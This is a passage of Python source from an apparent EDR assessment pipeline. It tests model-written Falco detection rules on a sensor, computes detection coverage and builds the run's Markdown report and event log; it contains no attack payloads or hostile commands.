    workdir = tempfile.mkdtemp(prefix="edr-rules-")
    refs = " ".join(f"-r {p}" for p in _sensor_rule_files())
    live = []
    for n, f in enumerate(c for c in candidates
                          if c["proposed_rule"].get("status") in (None, "proposed")):
        local, inside = os.path.join(workdir, f"candidate{n}.yaml"), f"/tmp/{CANDIDATE_PREFIX}check{n}.yaml"
        with open(local, "w", encoding="utf-8") as fh:
            fh.write(f["proposed_rule"]["yaml"] + "\n")
        copied = run_host_cmd(f"docker cp {local} {FALCO_CONTAINER}:{inside}", timeout=30)
        out = ("RC=1" if copied.startswith("<") else run_host_cmd(
            f"docker exec {FALCO_CONTAINER} falco --dry-run {refs} -r {inside} 2>&1; echo RC=$?",
            timeout=90))
        run_host_cmd(f"docker exec {FALCO_CONTAINER} rm -f {inside}", timeout=20)
        if _dry_run_ok(out):
            live.append(f)
        else:
            settle(f, "invalid", _dry_run_error(out))

    filename = f"{CANDIDATE_PREFIX}{re.sub(r'[^A-Za-z0-9_.-]', '_', engagement)[:40]}.yaml"
    try:
        if live:
            # 3. All valid rules go in together: one reload for all of them.
            local = os.path.join(workdir, filename)
            with open(local, "w", encoding="utf-8") as fh:
                fh.write("# Rules written by the model for the techniques Falco missed.\n"
                         "# Loaded by the EDR pipeline only to test them; removed afterwards.\n\n"
                         + "\n\n".join(f["proposed_rule"]["yaml"] for f in live) + "\n")
            copied = run_host_cmd(f"docker cp {local} {FALCO_CONTAINER}:{SENSOR_RULES_DIR}/{filename}",
                                  timeout=30)
            if copied.startswith("<") or "Error" in copied:
                raise RuntimeError(f"could not copy the rules into the sensor: {copied[:160]}")
            if not _sensor_reload():
                raise RuntimeError("the sensor did not report events again after loading the proposed rules")
            loaded_ok, detail = _sensor_loaded(filename)
            if loaded_ok is False:
                for f in live:
                    settle(f, "not_loaded", detail or "Falco did not load the proposed rules")
                live = []
        # 4. Each missed probe runs again; the rule must alert on the probe itself.
        for f in live:
            f["proposed_rule"]["catch"] = _rule_on_probe(engagement, edr, f)
        # 5. And stay quiet while nothing and while common commands run.
        noise = _rules_at_rest(edr, live, REST_CHECK_S) if live else {}
        for f in live:
            pr = f["proposed_rule"]
            caught, why, evidence = pr.pop("catch")
            loud = [f"{name}: {r} at rest, {b} on common commands"
                    for name, (r, b) in noise.items() if (r or b) and name in pr["rule_names"]]
            if not caught:
                settle(f, "no_catch", why)
            elif loud:
                settle(f, "noisy", "fires without the probe — " + "; ".join(loud))
            else:
                pr["evidence"] = evidence
                settle(f, "verified", f"alerts on the probe; silent for {REST_CHECK_S:.0f}s at rest "
                                      "and on common commands")
    finally:
        # 6. The sensor gets its own rule set back, whatever happened above, and
        #    must be healthy afterwards.
        try:
            _remove_candidate_rules()
        except Exception as exc:
            print(f"  [rules] could not take the test rules out of the sensor: {exc}")
        shutil.rmtree(workdir, ignore_errors=True)
        health = sensor_health(edr, reason="after testing proposed rules", window_s=10)
        SENSOR_LOG.append({k: health.get(k) for k in (
            "checked_at", "reason", "before", "status", "restarted", "restart_ok", "rotated")})
        if health.get("restarted") or health.get("status") != "ok":
            emit_event("sensor_health", stage="rule-test", final=False, **{k: health.get(k) for k in (
                "reason", "status", "restarted", "rotated", "restart_reason")})
    counts = _rules_counts(findings)
    emit_event("close_gaps", phase="done", engagement=engagement, **counts)
    return counts


def _rules_counts(findings: list) -> dict:
    """How many of the model's rules ended in each state."""
    counts = dict(proposed=0, verified=0, noisy=0, no_catch=0, invalid=0, not_loaded=0, not_tested=0)
    for f in findings:
        pr = f.get("proposed_rule") or {}
        if not pr.get("yaml"):
            continue
        counts["proposed"] += 1
        status = pr.get("status", "proposed")
        counts[status if status in counts and status != "proposed" else "not_tested"] += 1
    return counts


def _rules_summary(findings: list) -> dict:
    """What became of the model's rules, for the result record and the report."""
    out = {"proposed": 0, "verified": [], "noisy": [], "not_tested": [], "rejected": [],
           "without_rule": []}
    for f in findings:
        if f.get("verdict") != "missed" or f.get("skipped"):
            continue
        pr = f.get("proposed_rule") or {}
        if not pr.get("yaml"):
            out["without_rule"].append(f["technique_id"])
            continue
        out["proposed"] += 1
        names = pr.get("rule_names") or _candidate_rule_names(pr["yaml"])
        status = pr.get("status", "proposed")
        label = f"{f['technique_id']}: {', '.join(names) or pr.get('name', '(unnamed)')}"
        if status == "verified":
            out["verified"].append(label)
        elif status == "noisy":
            out["noisy"].append(label)
        elif status in ("proposed", "not_tested", "not_loaded"):
            out["not_tested"].append(label)
        else:
            out["rejected"].append(label)
    return out


def write_rules_file(engagement: str, findings: list) -> str:
    """The verified rules as one file the operator can drop into rules.d."""
    verified = [f for f in findings if (f.get("proposed_rule") or {}).get("status") == "verified"]
    if not verified:
        return ""
    parts = ["# Falco rules written by the model during the EDR assessment and verified on the",
             "# sensor: each one alerted on its probe when the probe ran again, and stayed silent",
             f"# at rest and on common commands. Engagement: {engagement}.",
             "# Adopt them by copying this file into /etc/falco/rules.d/ and reloading Falco."]
    for f in verified:
        parts.append(f"\n# {f['technique_id']} — {f.get('technique_name', '')}\n"
                     + f["proposed_rule"]["yaml"])
    text = "\n".join(parts) + "\n"
    (RESULTS_DIR / f"{engagement}-falco-rules.yaml").write_text(text, encoding="utf-8")
    write_vault(engagement, "edr-falco-rules.yaml", text)
    return text


# ── report stage ──────────────────────────────────────────────────────────────

def _report_model_input(engagement: str, edr: str, target_os: str, findings: list,
                        c: dict) -> str:
    """What the report model is shown: the totals, then one line per technique.

    It used to get the first 1,200 characters of the JSON record: whichever keys
    came first, and no finding at all. With no counts in reach it repeated the
    example answer from its instructions ("15 techniques, 37 %" for a
    28-technique, 57.1 % run).
    """
    evidence = {
        "falco_rule_attributed_to_probe": "a Falco rule fired on the probe",
        "probe_confirmed_no_attributed_alert": "the probe ran and no Falco rule referenced it",
        "probe_execution_unconfirmed": "the probe's execution could not be confirmed",
        "probe_not_trusted_to_exercise_technique": "the probe did not run the real technique",
        "pipeline_exception": "the pipeline crashed on this technique",
    }
    per_technique = []
    for f in findings:
        rule = ", ".join(f.get("detected_by_rules") or [])
        why = (rule or evidence.get(f.get("decision_evidence") or "", "")
               or f.get("reason") or "")
        state = "not tested" if f.get("skipped") else f.get("verdict", "?")
        per_technique.append(f"{f.get('technique_id')} | {f.get('technique_name', '')} | "
                             f"{f.get('severity', '')} | {state}" + (f" | {why}" if why else ""))
    rules = _rules_summary(findings)
    return "\n".join([
        f"Engagement {engagement}: {edr} on {target_os}, outcome {c.get('outcome', 'complete')}.",
        f"Tested {c.get('tested', 0)} of {len(findings)} techniques: {c.get('detected', 0)} detected, "
        f"{c.get('missed', 0)} missed, {c.get('uncertain', 0)} uncertain, "
        f"{c.get('skipped', 0)} not tested. Coverage {c.get('coverage_pct', 0)} % (detected / tested).",
        f"Critical-severity misses: {', '.join(c.get('critical_misses') or []) or 'none'}.",
        f"Rules written by the model for the misses: {rules['proposed']} proposed, "
        f"{len(rules['verified'])} verified on the sensor"
        + (f" ({'; '.join(rules['verified'])})" if rules["verified"] else "") + f", "
        f"{len(rules['noisy'])} too noisy, {len(rules['rejected'])} rejected by Falco, "
        f"{len(rules['not_tested'])} not tested; "
        f"{len(rules['without_rule'])} miss(es) came without a rule. "
        f"Coverage with the verified rules adopted: {c.get('coverage_with_rules_pct', 0)} %. "
        "A verified rule alerted on its probe and stayed silent at rest; it is a proposal, "
        "not a change already made to the sensor.",
        "id | technique | severity | verdict | rule that fired (or the reason):",
        *per_technique,
    ])


def run_report_stage(engagement: str, edr: str, target_os: str, findings: list[dict]) -> str:
    tested  = [f for f in findings if not f.get("skipped")]
    missed  = [f for f in tested if f["verdict"] == "missed"]
    detected= [f for f in tested if f["verdict"] == "detected"]
    uncertain=[f for f in tested if f["verdict"] == "uncertain"]
    skipped = [f for f in findings if f.get("skipped")]

    coverage_pct = (len(detected) / len(tested) * 100) if tested else 0.0

    # R4: denominator = techniques for this OS only, not entire 94-technique matrix
    os_techniques = [t for t in TECHNIQUE_MATRIX
                     if t["os"] == target_os and t["id"] not in EXCLUDED_IDS]
    matrix_summary = {
        "edr":            edr,
        "os":             target_os,
        "timestamp":      datetime.now(timezone.utc).isoformat(),   # report build time
        # when the run itself started and ended (the timestamp above used to be
        # the only time in the file: the end of a run, hours after its start)
        "engagement":     engagement,
        "started_at":     RUN_META.get("started_at"),
        "ended_at":       datetime.now(timezone.utc).isoformat(),
        "duration_s":     _run_duration_s(),
        "outcome":        RUN_META.get("outcome", "complete"),
        "sensor_events":  list(SENSOR_LOG),
        "llm_stats":      _llm_stats(),
        # `findings` contains every technique selected for this run, including
        # explicit skipped entries. Keep the full available matrix size separately
        # so `--only` runs do not advertise an unrelated denominator.
        "techniques_total":   len(findings),
        "techniques_available": len(os_techniques),
        "techniques_tested":  len(tested),
        "detected":       len(detected),
        "missed":         len(missed),
        "uncertain":      len(uncertain),
        "skipped":        len(skipped),
        "coverage_pct":   round(coverage_pct, 1),
        "critical_misses":[f["technique_id"] for f in missed if f.get("severity") == "CRITICAL"],
        "findings":       findings,
    }
    # What became of the rules the model wrote for the misses (close_gaps).
    rules = _rules_summary(findings)
    matrix_summary["rules"] = rules
    verified_ids = {label.split(":")[0] for label in rules["verified"]}
    with_rules = [f for f in tested if f["verdict"] == "detected" or f["technique_id"] in verified_ids]
    matrix_summary["coverage_with_rules_pct"] = round(len(with_rules) / len(tested) * 100, 1) if tested else 0.0

    # The model writes the commentary, so it is shown the whole result
    # (see _report_model_input).
    report_input = _report_model_input(engagement, edr, target_os, findings, {
        "tested": len(tested), "detected": len(detected), "missed": len(missed),
        "uncertain": len(uncertain), "skipped": len(skipped),
        "coverage_pct": matrix_summary["coverage_pct"],
        "critical_misses": matrix_summary["critical_misses"],
        "coverage_with_rules_pct": matrix_summary["coverage_with_rules_pct"],
        "outcome": matrix_summary["outcome"]})
    context = {
        "edr": edr,
        "os": target_os,
        "state": read_vault(engagement, "state.md"),
        "deadends": "",
        "technique": {},
        "prior_output": report_input,
        "surface_info": "",
    }
    report_result = run_stage("report", engagement, context)

    # Write final deliverable
    matrix_summary["llm_stats"] = _llm_stats()
    matrix_summary["model"] = matrix_summary["llm_stats"]["model"]
    if write_rules_file(engagement, findings):
        matrix_summary["rules_file"] = f"{engagement}-falco-rules.yaml"
    report_md = _build_report_md(edr, target_os, matrix_summary, report_result)
    write_vault(engagement, "edr-report.md", report_md)

    # Save raw JSON + per-call LLM telemetry sidecar (model-comparison evidence)
    stamp = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%S")
    json_path = RESULTS_DIR / f"{engagement}-{edr}-{stamp}.json"
    json_path.write_text(json.dumps(matrix_summary, indent=2))
    if LLM_METRICS:
        (RESULTS_DIR / f"{engagement}-{edr}-{stamp}.llm-metrics.jsonl").write_text(
            "\n".join(json.dumps(m) for m in LLM_METRICS))

    print(f"\n[pipeline] report written → targets/{engagement}/edr-report.md")
    print(f"[pipeline] JSON          → {json_path}")
    return report_md


def _summary_sentence(matrix: dict) -> str:
    """The run's facts in one paragraph, computed from the record — never model-written."""
    tested = matrix.get("techniques_tested", 0)
    counts = (f"{matrix.get('detected', 0)} detected, {matrix.get('missed', 0)} missed, "
              f"{matrix.get('uncertain', 0)} uncertain, {matrix.get('skipped', 0)} not tested")
    facts = [f"**{tested} techniques tested: {counts}. Coverage {matrix.get('coverage_pct')} %.**"]
    run = f"Run {matrix.get('outcome') or 'complete'}"
    if matrix.get("duration_s") is not None:
        run += f" in {_fmt_duration(matrix['duration_s'])}"
    checks = matrix.get("sensor_events") or []
    if checks:
        run += (f"; the sensor was checked {len(checks)} time{'' if len(checks) == 1 else 's'}"
                f" and restarted {sum(1 for e in checks if e.get('restarted'))} time"
                f"{'' if sum(1 for e in checks if e.get('restarted')) == 1 else 's'}")
    facts.append(run + ".")
    crit = matrix.get("critical_misses") or []
    facts.append(("Critical-severity techniques not detected: " + ", ".join(crit) + ".") if crit
                 else "No critical-severity technique went undetected.")
    rules = matrix.get("rules") or {}
    if rules.get("proposed"):
        text = (f"The model wrote a rule for {rules['proposed']} of the {matrix.get('missed', 0)} "
                "misses; the sensor confirmed "
                + (f"{len(rules['verified'])} of them ({'; '.join(rules['verified'])})"
                   if rules["verified"] else "none of them")
                + f", found {len(rules['noisy'])} too noisy and rejected "
                  f"{len(rules['rejected'])}; {len(rules['not_tested'])} were not tested.")
        if matrix.get("coverage_with_rules_pct") is not None:
            text += (f" With the confirmed rules adopted the coverage would be "
                     f"{matrix['coverage_with_rules_pct']} %.")
        facts.append(text + "*The verdicts and the coverage figure are unchanged by this: the "
                     "rules were tested and taken back out.*")
    return " ".join(facts)


RULE_STATUS_TEXT = {
    "verified":   "Verified on the sensor: alerts on the probe, silent at rest and on common commands",
    "noisy":      "Catches the probe, but also fires without it — too broad to adopt as it is",
    "no_catch":   "Loaded by Falco, but did not alert on the probe",
    "invalid":    "Rejected before loading",
    "not_loaded": "Falco did not load the file",
    "not_tested": "Not tested on the sensor in this run",
}


def _rules_section(matrix: dict) -> list:
    """The model's rules for the misses and what the sensor said about them."""
    with_rule = [f for f in matrix["findings"] if (f.get("proposed_rule") or {}).get("yaml")]
    if not with_rule:
        return []
    verified = [f for f in with_rule if f["proposed_rule"].get("status") == "verified"]
    lines = [
        "\n## Detection rules written by the model",
        f"For {len(with_rule)} of the {matrix.get('missed', 0)} misses the model wrote a Falco rule. "
        "Each one was loaded into the sensor and tested: the missed probe runs again, and the rule "
        "must alert on that probe and stay silent while nothing happens and while common commands "
        "run. The sensor's own rule files were restored afterwards — a verified rule is a gap the "
        "model closed, not a change already made to the sensor.\n",
        "| Technique | Rule | Result of the test |",
        "|-----------|------|--------------------|",
    ]
    for f in with_rule:
        pr = f["proposed_rule"]
        status = pr.get("status", "proposed")
        cell = RULE_STATUS_TEXT.get(status, status)
        if pr.get("detail") and status != "verified":
            cell += f" — {pr['detail']}"
        lines.append(f"| {f['technique_id']} | {pr.get('name', '')} | {cell.replace('|', '/')} |")
    if verified:
        lines += [
            "",
            f"**{len(verified)} rule(s) verified.** Coverage is {matrix['coverage_pct']} % with the "
            f"sensor as configured, {matrix.get('coverage_with_rules_pct')} % with these rules "
            f"adopted. Each was tested on one probe, {REST_CHECK_S:.0f} s at rest and one burst of "
            "common commands: watch them on a real host before relying on them.",
        ]
        if matrix.get("rules_file"):
            lines.append(f"They are also saved as `{matrix['rules_file']}` next to this report's data.")
        for f in verified:
            lines += ["", f"### {f['technique_id']}: {f.get('technique_name', '')}", "",
                      "```yaml", f["proposed_rule"]["yaml"].rstrip(), "```"]
    return lines


def _build_report_md(edr: str, target_os: str, matrix: dict, report_result: dict) -> str:
    ts = matrix["timestamp"]
    crit_misses = matrix["critical_misses"]
    model = matrix.get("model") or "the language model"
    lines = [
        f"# EDR Security Test Report: {edr}",
        f"**Date:** {ts}  |  **OS:** {target_os}  |  **Coverage:** {matrix['coverage_pct']}%\n",
        "## Executive Summary",
        _summary_sentence(matrix),
        "",
        f"*The commentary below was written by {model} after the run. It decided no "
        "verdict: the figures above and the tables below come from the test record.*\n",
        report_result.get("executive_summary", "_The model returned no summary._"),
        "\n## Coverage Matrix",
        f"| Metric | Value |",
        f"|--------|-------|",
        f"| Techniques tested | {matrix['techniques_tested']} |",
        f"| Detected | {matrix['detected']} |",
        f"| Missed | {matrix['missed']} |",
        f"| Uncertain | {matrix['uncertain']} |",
        f"| Skipped (not run) | {matrix['skipped']} |",
        f"| **Coverage %** | **{matrix['coverage_pct']}%** |",
    ]
    if crit_misses:
        lines += ["\n## CRITICAL Misses", "These techniques were NOT detected — immediate risk:\n"]
        for tid in crit_misses:
            f = next((x for x in matrix["findings"] if x.get("technique_id") == tid), {})
            lines.append(f"### {tid}: {f.get('technique_name','')}")
            lines.append(f"- **MITRE:** {f.get('mitre','')}")
            lines.append(f"- **Root cause:** {f.get('root_cause','unknown')}")
            lines.append(f"- **Recommendation:** {f.get('recommendation','')}\n")

    lines += _rules_section(matrix)
    lines += ["\n## All Findings"]
    for f in matrix["findings"]:
        if f.get("skipped"):
            continue
        icon = "MISSED" if f["verdict"] == "missed" else ("DETECTED" if f["verdict"] == "detected" else "UNCERTAIN")
        lines.append(f"### [{icon}] {f['technique_id']}: {f['technique_name']}")
        lines.append(f"- Category: {f['category']} | MITRE: {f['mitre']} | Severity: {f['severity']}")
        lines.append(f"- Confidence: {f['confidence']}")
        if f.get("probe_error"):
            lines.append(f"- Pipeline / probe note: {f['probe_error']}")
        if f.get("root_cause"):
            lines.append(f"- Root cause: {f['root_cause']}")
        if f.get("recommendation"):
            lines.append(f"- Fix: {f['recommendation']}")
        pr = f.get("proposed_rule") or {}
        if pr.get("yaml"):
            lines.append(f"- Rule written by the model: {pr.get('name', '')} — "
                         f"{RULE_STATUS_TEXT.get(pr.get('status'), pr.get('status'))}")
        lines.append("")

    skipped_findings = [f for f in matrix["findings"] if f.get("skipped")]
    if skipped_findings:
        lines += ["\n## Skipped / Not Run"]
        for f in skipped_findings:
            lines.append(
                f"### [SKIPPED] {f.get('technique_id', 'unknown')}: "
                f"{f.get('technique_name', '')}"
            )
            lines.append(f"- Reason: {f.get('reason', 'not recorded')}\n")

    lines += [
        "\n## Recommendations",
        f"*Written by {model} from the results above. The fix for each finding is listed with it.*\n",
        report_result.get("recommendations", "_See individual findings._"),
    ]
    return "\n".join(lines)


# ── main pipeline ─────────────────────────────────────────────────────────────

# Cooperative pause. Freezing the process with SIGSTOP also froze any model
# request in flight, which then timed out. A pause now takes effect between
# techniques instead: SIGUSR1 = pause, SIGUSR2 = resume.
_PAUSE = {"paused": False, "engagement": None}


def _on_pause_signal(signum, frame):
    want = signum == signal.SIGUSR1
    if _PAUSE["paused"] == want:
        return
    _PAUSE["paused"] = want
    emit_event("run_paused" if want else "run_resumed",
               engagement=_PAUSE["engagement"] or "",
               reason="paused by operator" if want else "resumed by operator")


def _wait_while_paused():
    """Block between techniques while the operator has the run paused."""
    if not _PAUSE["paused"]:
        return
    print("[edr-pipeline] PAUSED — waiting for resume")
    while _PAUSE["paused"]:
        time.sleep(0.5)
    print("[edr-pipeline] resumed")


def _midrun_sensor_check(edr: str, findings: list, healthy_at: int, before_id: str):
    """Probe the sensor between techniques. Returns (healthy_at, status).

    When the sensor proves degraded (the VM slept, and the container came back
    with a stale clock or delayed alerts), the misses recorded since the previous
    healthy check were measured by a sensor that may already have been failing.
    They are re-labelled uncertain — a miss that cannot be trusted is not counted.
    `before_id` None names the check after the last technique.
    """
    final = before_id is None      # after the last technique: nothing is left to skip
    reason = ("final check after the last technique" if final
              else f"mid-run check before {before_id}")
    res = sensor_health(edr, reason=reason, window_s=8)
    RUN_META["sensor_checks"] = RUN_META.get("sensor_checks", 0) + 1
    RUN_META["last_sensor"] = {k: res.get(k) for k in (
        "status", "restarted", "restart_ok", "restart_reason")}
    SENSOR_LOG.append({k: res.get(k) for k in (
        "checked_at", "reason", "before", "status", "restarted", "restart_ok",
        "rotated", "restart_reason")})
    if res.get("restarted") or res.get("status") != "ok":
        emit_event("sensor_health", stage="final" if final else "mid-run", final=final,
                   **{k: res.get(k) for k in (
                       "reason", "status", "restarted", "rotated", "restart_reason",
                       "canary_latency_s", "sensor_clock_skew_s")})
    # Without a repair attempt there is no "before" probe on record: the state
    # measured now is the state the sensor was in.
    was = (res.get("before") or {}).get("status") or res.get("status")
    if was == "ok":
        return len(findings), res.get("status", "unknown")
    why = res.get("restart_reason") or was
    for f in findings[healthy_at:]:
        if f.get("verdict") == "missed" and not f.get("skipped"):
            f["verdict"] = "uncertain"
            f["sensor_note"] = (f"Measured while the sensor was degraded ({why}); "
                                "the miss is not counted")
            emit_event("verdict", technique_id=f["technique_id"],
                       name=f.get("technique_name", ""), category=f.get("category", ""),
                       mitre=f.get("mitre", ""), severity=f.get("severity", ""),
                       verdict="uncertain", confidence=f.get("confidence", ""),
                       revised_from="missed", reason=f["sensor_note"])
    return len(findings), res.get("status", "unknown")


def run_pipeline(engagement: str, edr: str, target_os: str,
                 technique_ids: list[str] | None = None,
                 parallel: bool = True):
    """Run the pipeline; the event log always gets a terminal event.

    run_done (normal end), run_aborted (preflight), run_stopped (Stop button)
    or run_failed (uncaught exception). Without this wrapper a run that died
    right after run_start left the dashboard at "run started" and then nothing.
    """
    _STOPPED["engagement"] = engagement
    _PAUSE.update(paused=False, engagement=engagement)
    try:
        prev_handler = signal.signal(signal.SIGTERM, _on_sigterm)
    except ValueError:      # not the main thread: no handler, default SIGTERM
        prev_handler = None
    prev_pause = []
    for sig in (signal.SIGUSR1, signal.SIGUSR2):
        try:
            prev_pause.append((sig, signal.signal(sig, _on_pause_signal)))
        except (ValueError, AttributeError):
            pass
    try:
        _run_pipeline_inner(engagement, edr, target_os, technique_ids, parallel)
    except KeyboardInterrupt:
        emit_event("run_stopped", engagement=engagement, reason="interrupted (Ctrl-C)")
        raise
    except BaseException as exc:     # the event log must learn of the death
        traceback.print_exc()
        emit_event("run_failed", engagement=engagement, edr=edr, os=target_os,
                   error=f"{type(exc).__name__}: {exc}"[:600])
        raise
    finally:
        if prev_handler is not None:
            signal.signal(signal.SIGTERM, prev_handler)
        for sig, handler in prev_pause:
            signal.signal(sig, handler)
        _STOPPED["engagement"] = None
        _PAUSE["engagement"] = None


def _run_pipeline_inner(engagement: str, edr: str, target_os: str,
                        technique_ids: list[str] | None = None,
                        parallel: bool = True):
    reset_event_log()
    SENSOR_LOG.clear()
    _SENSOR.clear()      # the sensor's rule files and fields are read anew for every run
    RUN_OUTCOME["code"] = 0
    RUN_META.clear()
    RUN_META.update(started_at=datetime.now(timezone.utc).isoformat(), outcome="complete",
                    sensor_checks=0)
    _PAUSE.update(paused=False, engagement=engagement)
    _backend = "openrouter" if OPENROUTER_API_KEY else "ollama"
    _model = OPENROUTER_MODEL if OPENROUTER_API_KEY else STAGE_MODELS["probe"]
    if OPENROUTER_API_KEY:
        print(f"[edr-pipeline] engagement={engagement} edr={edr} os={target_os}")
        print(f"[edr-pipeline] LLM backend: OpenRouter ({OPENROUTER_MODEL}) reasoning.effort={OPENROUTER_EFFORT}")
    else:
        print(f"[edr-pipeline] engagement={engagement} edr={edr} os={target_os}")
        print(f"[edr-pipeline] LLM backend: Ollama local ({OLLAMA_BASE})")
    emit_event("run_start", engagement=engagement, edr=edr, os=target_os,
               backend=_backend, model=_model,
               effort=(OPENROUTER_EFFORT if OPENROUTER_API_KEY else None))

    # R1: Preflight health checks — abort on critical issues
    print("\n[edr-pipeline] PREFLIGHT checks")
    emit_event("preflight", phase="start", edr=edr)
    issues = preflight_check(edr, target_os)
    if issues:
        for issue in issues:
            print(f"  [preflight] {issue}")
        critical = [i for i in issues if i.startswith("CRITICAL")]
        if critical:
            print("\n[edr-pipeline] ABORTED — fix critical issues above before running")
            write_vault(engagement, "preflight-failures.md",
                        f"# Preflight failures\n\n" + "\n".join(f"- {i}" for i in issues))
            emit_event("run_aborted", engagement=engagement, edr=edr, os=target_os,
                       stage="preflight", issues=issues, health=dict(PREFLIGHT_HEALTH))
            RUN_META["outcome"] = "aborted at preflight"
            RUN_OUTCOME["code"] = 2
            return
        emit_event("preflight", phase="done", status="warning", issues=issues,
                   health=dict(PREFLIGHT_HEALTH))
        print("  [preflight] non-critical warnings — continuing with caution")
    else:
        emit_event("preflight", phase="done", status="passed", issues=[],
                   health=dict(PREFLIGHT_HEALTH))
        print("  [preflight] all checks passed")

    # A sensor repaired before the run is part of the run's record: the operator
    # sees the restart in the feed, and it is counted in run_done.sensor_restarts.
    if PREFLIGHT_HEALTH.get("restarted"):
        emit_event("sensor_restart", stage="preflight", final=False,
                   **{k: PREFLIGHT_HEALTH.get(k) for k in (
                       "status", "restarted", "restart_ok", "rotated",
                       "restart_reason", "canary_latency_s", "sensor_clock_skew_s")})

    # Filter technique matrix to target OS (and optional ID list)
    techniques = [
        t for t in TECHNIQUE_MATRIX
        if t["os"] == target_os
        and t["id"] not in EXCLUDED_IDS
        and (not technique_ids or t["id"] in technique_ids)
    ]
    print(f"[edr-pipeline] {len(techniques)} techniques selected")
    emit_event("techniques_selected", count=len(techniques),
               ids=[t["id"] for t in techniques],
               techniques=[{"id": t["id"], "name": t["name"],
                            "category": t["category"], "mitre": t["mitre"],
                            "severity": t["severity"],
                            "probe_hint": (t.get("probe_hint", "") or "")[:1500],
                            "expected": t.get("expected", "")} for t in techniques])

    # Stage 0: Surface enumeration
    print("\n[edr-pipeline] SURFACE stage")
    emit_event("surface_start")
    surface = run_surface_stage(engagement, edr, target_os)
    emit_event("surface_done")
    append_vault(engagement, "state.md",
                 f"\n## EDR Surface [{datetime.now(timezone.utc).isoformat()}]\n```json\n{json.dumps(surface.get('raw_surface',{}), indent=2)}\n```\n")

    findings = []
    sensor_failed = ""     # why the run stopped early (sensor could not be repaired)
    healthy_at = 0         # findings[:healthy_at] were measured by a healthy sensor

    if parallel:
        # Run independent probe/measure/rootcause in parallel (max 5 concurrent)
        with concurrent.futures.ThreadPoolExecutor(max_workers=5) as pool:
            futs = {
                pool.submit(test_technique, t, engagement, edr, surface): t
                for t in techniques
            }
            for fut in concurrent.futures.as_completed(futs):
                technique = futs[fut]
                try:
                    findings.append(fut.result())
                except Exception as exc:
                    print(f"  [technique] {technique['id']} pipeline error: {exc}")
                    findings.append(_pipeline_exception_finding(technique, engagement, exc))
    else:
        for n, t in enumerate(techniques):
            _wait_while_paused()
            if n and SENSOR_CHECK_EVERY and n % SENSOR_CHECK_EVERY == 0:
                healthy_at, state = _midrun_sensor_check(edr, findings, healthy_at, t["id"])
                if state != "ok":
                    tried = (RUN_META.get("last_sensor") or {}).get("restarted")
                    how = (" and a restart did not cure it" if tried else
                           "" if HEAL_SENSOR else
                           " (automatic restart is disabled: EDR_HEAL_SENSOR=0)")
                    sensor_failed = f"the sensor is {state}{how}"
                    print(f"\n[edr-pipeline] STOPPED — {sensor_failed} (before {t['id']})")
                    break
            try:
                findings.append(test_technique(t, engagement, edr, surface))
            except Exception as exc:
                print(f"  [technique] {t['id']} pipeline error: {exc}")
                findings.append(_pipeline_exception_finding(t, engagement, exc))

        if not sensor_failed and len(findings) > healthy_at:
            # The techniques measured since the last check deserve the same proof
            # as the ones before it: a miss is backed by a healthy canary after it.
            _, state = _midrun_sensor_check(edr, findings, healthy_at, None)
            if state != "ok":
                RUN_META["outcome"] = f"finished on a failing sensor ({state} at the end)"

    if sensor_failed:
        # Nothing more can be measured on a blind sensor: say so, instead of
        # recording misses that mean nothing.
        for t in techniques[n:]:
            reason = f"not tested — {sensor_failed}"
            emit_event("verdict", technique_id=t["id"], name=t["name"],
                       category=t["category"], mitre=t["mitre"],
                       severity=t["severity"], verdict="skipped",
                       confidence="n/a", reason=reason)
            findings.append({
                "technique_id":   t["id"],
                "technique_name": t["name"],
                "category":       t["category"],
                "mitre":          t["mitre"],
                "severity":       t["severity"],
                "skipped":        True,
                "reason":         reason,
                "probe_stage":    "blocked",
                "alert_fired":    None,
            })
        RUN_META["outcome"] = f"stopped early: {sensor_failed}"
        RUN_OUTCOME["code"] = 3

    # The rules the model wrote for the misses, tested on the sensor itself.
    # They change no verdict: coverage is what the sensor as configured sees. A
    # rule that passes is reported apart, as a gap the model closed.
    _SENSOR.clear()      # the sensor's rule files and fields are read anew for every run
    RUN_META["rules"] = _rules_counts(findings)
    if CLOSE_GAPS and edr == "falco" and not sensor_failed and RUN_META["rules"]["proposed"]:
        try:
            RUN_META["rules"] = close_gaps(engagement, edr, findings)
        except Exception as exc:
            # Testing rules must never cost the run its results. close_gaps has
            # already put the sensor's own rule files back (its finally block).
            traceback.print_exc()
            for f in findings:
                pr = f.get("proposed_rule") or {}
                if pr.get("yaml") and pr.get("status") in (None, "proposed"):
                    pr.update(status="not_tested",
                              detail=f"the rule test did not finish: {str(exc)[:300]}")
            RUN_META["rules"] = _rules_counts(findings)
            emit_event("close_gaps", phase="failed", engagement=engagement,
                       error=f"{type(exc).__name__}: {exc}"[:300], **RUN_META["rules"])
    else:
        for f in findings:
            pr = f.get("proposed_rule") or {}
            if pr.get("yaml") and pr.get("status") in (None, "proposed"):
                pr.update(status="not_tested", detail=(
                    "not tested: the sensor failed during the run" if sensor_failed else
                    "not tested: rule testing is off (EDR_CLOSE_GAPS=0)" if not CLOSE_GAPS else
                    "not tested in this run"))

    # Stage 4: Report
    print("\n[edr-pipeline] REPORT stage")
    run_report_stage(engagement, edr, target_os, findings)

    # Print summary
    tested   = [f for f in findings if not f.get("skipped")]
    missed   = [f for f in tested if f["verdict"] == "missed"]
    detected = [f for f in tested if f["verdict"] == "detected"]
    uncertain = [f for f in tested if f["verdict"] == "uncertain"]
    skipped   = [f for f in findings if f.get("skipped")]
    _stats = _llm_stats()
    _cost_total = round(sum(m.get("cost", 0) for m in LLM_METRICS), 6)
    print(f"\n[edr-pipeline] DONE")
    print(f"  Tested:   {len(tested)}")
    print(f"  Detected: {len(detected)}")
    print(f"  Missed:   {len(missed)}")
    if missed:
        print(f"  Missed IDs: {[f['technique_id'] for f in missed]}")
    # Rules of the model that the sensor confirmed: gaps it closed, apart from coverage.
    rules = RUN_META.get("rules") or {}
    rules_verified = [f["technique_id"] for f in tested
                      if (f.get("proposed_rule") or {}).get("status") == "verified"]
    if rules.get("proposed"):
        print(f"  Rules:    {rules_verified} verified of {rules['proposed']} proposed "
              f"({', '.join(f'{k}={v}' for k, v in rules.items() if k != 'proposed')})")
    emit_event("run_done",
               tested=len(tested), detected=len(detected), missed=len(missed),
               uncertain=len(uncertain), skipped=len(skipped),
               coverage_pct=round((len(detected) / len(tested) * 100) if tested else 0.0, 1),
               llm_calls=_stats["calls"],
               prompt_tokens=_stats.get("prompt_tokens_total", 0),
               eval_tokens=_stats.get("eval_tokens_total", 0),
               cost_total=_cost_total,
               outcome=RUN_META.get("outcome", "complete"),
